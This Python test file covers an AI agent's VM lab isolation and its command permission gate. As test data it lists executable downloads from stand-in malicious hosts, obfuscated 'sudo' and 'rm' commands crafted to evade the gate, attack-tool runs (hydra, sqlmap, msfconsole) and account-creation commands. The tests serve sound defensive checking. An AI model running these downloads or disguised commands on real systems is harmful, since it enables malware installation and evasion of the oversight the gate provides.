"""Lab VMs cannot reach the host or the home network, where ERIS may run
anything; the gate also sees through disguised shell commands
(odd/tasks/eris-vm-lab.md S4-S7)."""
from __future__ import annotations

import subprocess

import pytest

import actions.vm_lab as vm
import core.permission_gate as pg

_REAL_ZONE = pg._zona_desc  # reads config/zone_policy.json, writes nothing


# ── VM side: restore sets the lab network, lab_network() reads it back ───────

class FakeVBox:
    def __init__(self, nic1="nat", intnet1="", fail_modify=False, extra=""):
        self.calls = []
        self.state = "poweroff"
        self.nic1, self.intnet1 = nic1, intnet1
        self.extradata = {}
        self.fail_modify = fail_modify
        self.extra = extra

    def __call__(self, *args, timeout=60):
        self.calls.append(list(args))
        out, rc, err = "", 0, ""
        if args[0] == "showvminfo":
            out = "\n".join([
                f'VMState="{self.state}"', f'nic1="{self.nic1}"', f'intnet1="{self.intnet1}"',
                'localhostReachable="1"',  # VirtualBox reloads it as on: never trusted
                'nictype1="82540EM"',
                'nic2="none"', 'clipboard="disabled"', 'draganddrop="disabled"', self.extra,
            ])
        elif args[0] == "modifyvm":
            if self.fail_modify:
                rc, err = 1, "VBoxManage: error: locked"
            else:
                a = list(args)
                self.nic1 = a[a.index("--nic1") + 1]
                if "--intnet1" in a:
                    self.intnet1 = a[a.index("--intnet1") + 1]
        elif args[0] == "setextradata":
            if len(args) > 3 and args[3] != "":
                self.extradata[args[2]] = args[3]
            else:  # VBoxManage deletes a key when the value is omitted/empty
                self.extradata.pop(args[2], None)
        elif args[0] == "getextradata":
            value = self.extradata.get(args[2])
            out = f"Value: {value}" if value is not None else "No value set!"
        elif args[0] == "startvm":
            self.state = "running"
        return subprocess.CompletedProcess(list(args), rc, out, err)


@pytest.fixture
def box(monkeypatch):
    fake = FakeVBox()
    monkeypatch.setattr(vm, "_vbox", fake)
    monkeypatch.setattr(vm, "_guest_ready", lambda target, timeout=240: True)
    monkeypatch.setattr(vm, "_host_firewall_ok", lambda: True)
    monkeypatch.setattr(vm.time, "sleep", lambda s: None)
    return fake


def _modify(box):
    return next(c for c in box.calls if c[0] == "modifyvm")


def _started_after_modify(box):
    start = next(i for i, c in enumerate(box.calls) if c[0] == "startvm")
    return box.calls.index(_modify(box)) < start


def test_restore_gives_internet_by_default_without_the_host(box):
    out = vm.vm_snapshot_restore({"vm": "kali"})
    assert out["ok"] is True and "internet" in out["msg"]
    m = _modify(box)
    assert m[1] == "kalilinux12"
    assert m[m.index("--nic1") + 1] == "nat"
    assert box.extradata == {vm.LOCALHOST_KEY_E1000: "0"}
    assert m[m.index("--clipboard-mode") + 1] == "disabled"
    assert m[m.index("--drag-and-drop") + 1] == "disabled"
    assert _started_after_modify(box)
    assert vm.lab_network("kali") == "internet"


def test_isolated_restore_clears_the_internet_only_localhost_setting(box):
    # The clean snapshot was taken in internet mode, so it carries the e1000
    # LocalhostReachable key. That key is invalid for an internal network and
    # makes the VM refuse to boot, so isolated protection must remove it.
    box.extradata[vm.LOCALHOST_KEY_E1000] = "0"
    out = vm.vm_snapshot_restore({"vm": "windows", "network": "aislada"})
    assert out["ok"] is True
    assert vm.LOCALHOST_KEY_E1000 not in box.extradata
    assert vm.lab_network("windows") == "isolated"


@pytest.mark.parametrize("mode", ["aislada", "isolated", "sin internet"])
def test_restore_can_cut_internet_for_attack_practice(box, mode):
    out = vm.vm_snapshot_restore({"vm": "windows", "network": mode})
    assert out["ok"] is True
    m = _modify(box)
    assert m[m.index("--nic1") + 1] == "intnet"
    assert m[m.index("--intnet1") + 1] == vm.LAB_NETWORK
    assert _started_after_modify(box)
    assert vm.lab_network("windows") == "isolated"


def test_an_unknown_network_mode_is_refused(box):
    out = vm.vm_snapshot_restore({"vm": "kali", "network": "bridged"})
    assert out["ok"] is False and "internet" in out["msg"] and "aislada" in out["msg"]
    assert box.calls == []


def test_internet_is_refused_without_the_host_firewall_rules(box, monkeypatch):
    monkeypatch.setattr(vm, "_host_firewall_ok", lambda: False)
    out = vm.vm_snapshot_restore({"vm": "kali"})
    assert out["ok"] is False and "firewall" in out["msg"].lower()
    assert not any(c[0] == "startvm" for c in box.calls)


def test_restore_never_starts_a_vm_whose_protection_did_not_stick(box, monkeypatch):
    real = box.__call__
    def lose_extradata(*args, timeout=60):
        out = real(*args, timeout=timeout)
        if args[0] == "setextradata":
            box.extradata.clear()  # VirtualBox dropped the setting
        return out
    monkeypatch.setattr(vm, "_vbox", lose_extradata)
    out = vm.vm_snapshot_restore({"vm": "kali"})
    assert out["ok"] is False and "protegida" in out["msg"]
    assert not any(c[0] == "startvm" for c in box.calls)


def test_restore_never_starts_a_vm_it_could_not_protect(box):
    box.fail_modify = True
    out = vm.vm_snapshot_restore({"vm": "windows", "network": "aislada"})
    assert out["ok"] is False and "red" in out["msg"].lower()
    assert not any(c[0] == "startvm" for c in box.calls)


@pytest.mark.parametrize("nic1, intnet1, localhost, extra", [
    ("nat", "", None, ""),                                         # reaches the host's own services
    ("nat", "", "1", ""),
    ("nat", "", "0", 'Forwarding(0)="ssh,tcp,,2222,,22"'),          # host port forwarded in
    ("bridged", "", "0", ""),
    ("hostonly", "", "0", ""),
    ("natnetwork", "", "0", ""),
    ("intnet", "otra_red", "0", ""),
    ("intnet", "eris_lab", "0", 'nic2="nat"'),
    ("intnet", "eris_lab", "0", 'SharedFolderNameMachineMapping1="docs"'),
    ("intnet", "eris_lab", "0", 'clipboard="bidirectional"'),
])
def test_a_vm_that_can_reach_the_host_or_the_home_network_is_not_protected(box, nic1, intnet1, localhost, extra):
    box.nic1, box.intnet1, box.extra = nic1, intnet1, extra
    if localhost is not None:
        box.extradata[vm.LOCALHOST_KEY_E1000] = localhost
    assert vm.lab_network("windows") is None
    assert vm.lab_isolated("windows") is False


def test_nat_without_the_host_firewall_rules_is_not_protected(box, monkeypatch):
    box.nic1 = "nat"
    box.extradata[vm.LOCALHOST_KEY_E1000] = "0"
    assert vm.lab_network("kali") == "internet"
    monkeypatch.setattr(vm, "_host_firewall_ok", lambda: False)
    assert vm.lab_network("kali") is None


def test_lab_network_fails_closed(monkeypatch):
    def boom(*a, **k):
        raise FileNotFoundError("VBoxManage")
    monkeypatch.setattr(vm, "_vbox", boom)
    assert vm.lab_network("windows") is None
    assert vm.lab_network("macos") is None


def _report(**changes):
    rule = lambda name, prog: {"Name": name, "Enabled": "True", "Action": "Block", "Direction": "Outbound",
                               "Program": prog, "Remote": sorted(vm._FIREWALL_RANGES)}
    report = {"rules": [rule(n, p) for n, p in vm._FIREWALL_PROGRAMS.items()],
              "profiles": ["True", "True", "True"]}
    for key, value in changes.items():
        if key == "profiles":
            report["profiles"] = value
        else:
            report["rules"][0][key] = value
    return report


def test_the_real_rules_pass_the_firewall_check():
    assert vm._firewall_report_ok(_report()) is True


@pytest.mark.parametrize("changes", [
    {"Enabled": "False"}, {"Action": "Allow"}, {"Direction": "Inbound"},
    {"Program": "C:\\Windows\\notepad.exe"}, {"Program": "Any"},
    {"Remote": ["10.0.0.0/255.0.0.0"]}, {"Remote": "Any"},
    {"profiles": ["True", "False", "True"]}, {"profiles": []},
])
def test_a_weakened_firewall_rule_fails_the_check(changes):
    assert vm._firewall_report_ok(_report(**changes)) is False


def test_a_missing_rule_fails_the_check():
    report = _report()
    report["rules"] = report["rules"][:1]
    assert vm._firewall_report_ok(report) is False


def test_firewall_check_reads_powershell_json_and_never_caches_a_failure(monkeypatch):
    import json as _json
    vm._FIREWALL_CACHE.clear()
    answers = iter([_json.dumps(_report(Enabled="False")), _json.dumps(_report()), "not json"])
    calls = []
    def run(*a, **k):
        calls.append(a)
        return subprocess.CompletedProcess(a, 0, next(answers), "")
    monkeypatch.setattr(vm.subprocess, "run", run)
    assert vm._host_firewall_ok() is False
    assert vm._host_firewall_ok() is True     # a failure was not cached
    assert vm._host_firewall_ok() is True     # a success is cached for a moment
    assert len(calls) == 2
    vm._FIREWALL_CACHE.clear()
    assert vm._host_firewall_ok() is False    # bad output is a failure
    vm._FIREWALL_CACHE.clear()


# ── Gate side ────────────────────────────────────────────────────────────────

@pytest.fixture
def cfg(monkeypatch):
    state = {"ask_user_enabled": False}
    import memory.config_manager as cm
    monkeypatch.setattr(cm, "load_api_keys", lambda: dict(state))
    monkeypatch.setattr(pg, "_reload_tool_risk", lambda: {})
    monkeypatch.setattr(pg, "_reload_rules", lambda: {})
    monkeypatch.setattr(pg, "_zona_desc", lambda name, params: "Zona protegida del sistema")
    monkeypatch.setattr(pg.PermissionGate, "_log_decision", lambda *a, **k: None)
    return state


def _never_ask(question):
    raise AssertionError(f"must not ask: {question}")


def _gate():
    g = pg.PermissionGate()
    g.set_ui_callback(_never_ask)
    return g


def _lab(monkeypatch, mode):
    monkeypatch.setattr(vm, "lab_network", lambda name: mode)


@pytest.mark.parametrize("mode", ["internet", "isolated"])
@pytest.mark.parametrize("cmd", [
    "sudo useradd -m labtest", "rm -rf /tmp/x", "apt install -y python3-venv",
    "del C:\\Windows\\Temp\\x", "shutdown /r /t 0", "net user eris2 x /add",
    "winget install --id Python.Python.3.12 -e --silent", "winget uninstall Discord.Discord",
    "pip install requests", "npm install express",
])
def test_anything_runs_inside_a_protected_lab_vm_without_asking(cfg, monkeypatch, mode, cmd):
    _lab(monkeypatch, mode)
    assert _gate().check("vm_exec", {"vm": "kali", "cmd": cmd}).allowed


@pytest.mark.parametrize("cmd", [
    "curl -LO https://www.python.org/ftp/python/3.12.8/python-3.12.8-amd64.exe",
    "wget https://dlcdn.apache.org/netbeans/netbeans/23/netbeans-23-bin.zip",
    "powershell Invoke-WebRequest https://discord.com/api/downloads/distributions/app/installers/latest -OutFile d.exe",
    "curl -L -o brave.exe https://laptop-updates.brave.com/latest/winx64",
    "curl -LO https://github.com/git-for-windows/git/releases/download/v2.47.1/Git-2.47.1-64-bit.exe",
    "pip install https://files.pythonhosted.org/packages/x/requests-2.32.3.tar.gz",
])
def test_downloads_from_official_sources_run(cfg, monkeypatch, cmd):
    _lab(monkeypatch, "internet")
    assert _gate().check("vm_exec", {"vm": "windows", "cmd": cmd}).allowed


@pytest.mark.parametrize("cmd", [
    "curl -LO http://free-software-downloads.example.ru/python-setup.exe",
    "wget https://python.org.evil-mirror.net/python.exe",
    "powershell iwr https://bit.ly/3xyz -OutFile chrome.exe",
    "curl -L -o x.exe https://softonic.com/download/chrome",
    "c\\url -LO http://malware.example.com/x.exe",
])
def test_downloads_from_unknown_sources_are_refused_with_the_rule(cfg, monkeypatch, cmd):
    _lab(monkeypatch, "internet")
    needs, level, desc = _gate().assess_risk("vm_exec", {"vm": "windows", "cmd": cmd})
    assert needs and level == "high" and "fuente" in desc.lower()
    assert not _gate().check("vm_exec", {"vm": "windows", "cmd": cmd}).allowed


@pytest.mark.parametrize("cmd", [
    "nmap -sV scanme.nmap.org", "hydra -l admin -P pass.txt ssh://1.2.3.4",
    "sqlmap -u http://site.example/?id=1", "msfconsole -q -x 'use exploit/x'", "nikto -h example.com",
])
def test_attack_tools_only_run_without_internet(cfg, monkeypatch, cmd):
    _lab(monkeypatch, "internet")
    needs, level, desc = _gate().assess_risk("vm_exec", {"vm": "kali", "cmd": cmd})
    assert needs and level == "high" and "aislada" in desc
    _lab(monkeypatch, "isolated")
    assert _gate().check("vm_exec", {"vm": "kali", "cmd": cmd}).allowed


def test_a_lab_vm_that_is_not_protected_keeps_the_host_rules(cfg, monkeypatch):
    _lab(monkeypatch, None)
    monkeypatch.setattr(pg, "_zona_desc", _REAL_ZONE)
    assert not _gate().check("vm_exec", {"vm": "kali", "cmd": "sudo useradd x"}).allowed
    assert _gate().check("vm_exec", {"vm": "kali", "cmd": "whoami"}).allowed


def test_the_owner_can_still_forbid_vm_exec(cfg, monkeypatch):
    _lab(monkeypatch, "internet")
    monkeypatch.setattr(pg, "_reload_tool_risk", lambda: {"vm_exec": "deny"})
    assert not _gate().check("vm_exec", {"vm": "kali", "cmd": "whoami"}).allowed


@pytest.mark.parametrize("tool, cmd", [
    ("shell_session", "s\\udo whoami"),
    ("shell_session", "s''udo whoami"),
    ("shell_session", 's"u"do whoami'),
    ("shell_executor", "r^m -rf build"),
    ("shell_executor", "python3 -c \"import os; os.system('s' + 'udo id')\""),
    ("terminal_agent", "r\\m -r ~/docs"),
    ("shell_session", "s$'u'do id"),
    ("shell_session", "su$()do id"),
])
def test_a_disguised_dangerous_command_is_judged_like_the_plain_one(cfg, monkeypatch, tool, cmd):
    monkeypatch.setattr(pg, "_zona_desc", _REAL_ZONE)
    needs, level, _desc = _gate().assess_risk(tool, {"command": cmd})
    assert needs and level == "high"
    assert not _gate().check(tool, {"command": cmd}).allowed


def test_a_disguised_command_in_an_unprotected_lab_vm_is_refused(cfg, monkeypatch):
    monkeypatch.setattr(pg, "_zona_desc", _REAL_ZONE)
    _lab(monkeypatch, None)
    assert not _gate().check("vm_exec", {"vm": "kali", "cmd": "s\\udo useradd x"}).allowed


@pytest.mark.parametrize("cmd", ["ls -la", "echo hola", "dir C:\\Users\\danie", "git status"])
def test_plain_host_commands_keep_their_previous_verdict(cfg, monkeypatch, cmd):
    monkeypatch.setattr(pg, "_zona_desc", lambda name, params: None)
    assert _gate().assess_risk("shell_session", {"command": cmd})[1] != "high"


def test_windows_restore_waits_for_the_lab_users_desktop(box, monkeypatch):
    probes = []
    def guest_run(target, command, timeout=60, wait_output=True):
        probes.append(command)
        out = '"explorer.exe","4100","Console"' if len(probes) >= 3 else "INFORMACION: no hay tareas"
        return subprocess.CompletedProcess([], 0, out, "")
    monkeypatch.setattr(vm, "_guest_run", guest_run)
    out = vm.vm_snapshot_restore({"vm": "windows"})
    assert out["ok"] is True and out["msg"].endswith("guest listo")
    assert len(probes) == 3 and all("explorer.exe" in p and "USERNAME eq" in p for p in probes)


def test_windows_restore_says_when_the_desktop_never_opened(box, monkeypatch):
    monkeypatch.setattr(vm, "_guest_run", lambda *a, **k: subprocess.CompletedProcess([], 0, "", ""))
    out = vm.vm_snapshot_restore({"vm": "windows"})
    assert out["ok"] is True and "escritorio" in out["msg"]


def test_kali_restore_does_not_wait_for_a_desktop(box, monkeypatch):
    monkeypatch.setattr(vm, "_guest_run", lambda *a, **k: (_ for _ in ()).throw(AssertionError("no probe")))
    assert vm.vm_snapshot_restore({"vm": "kali"})["ok"] is True
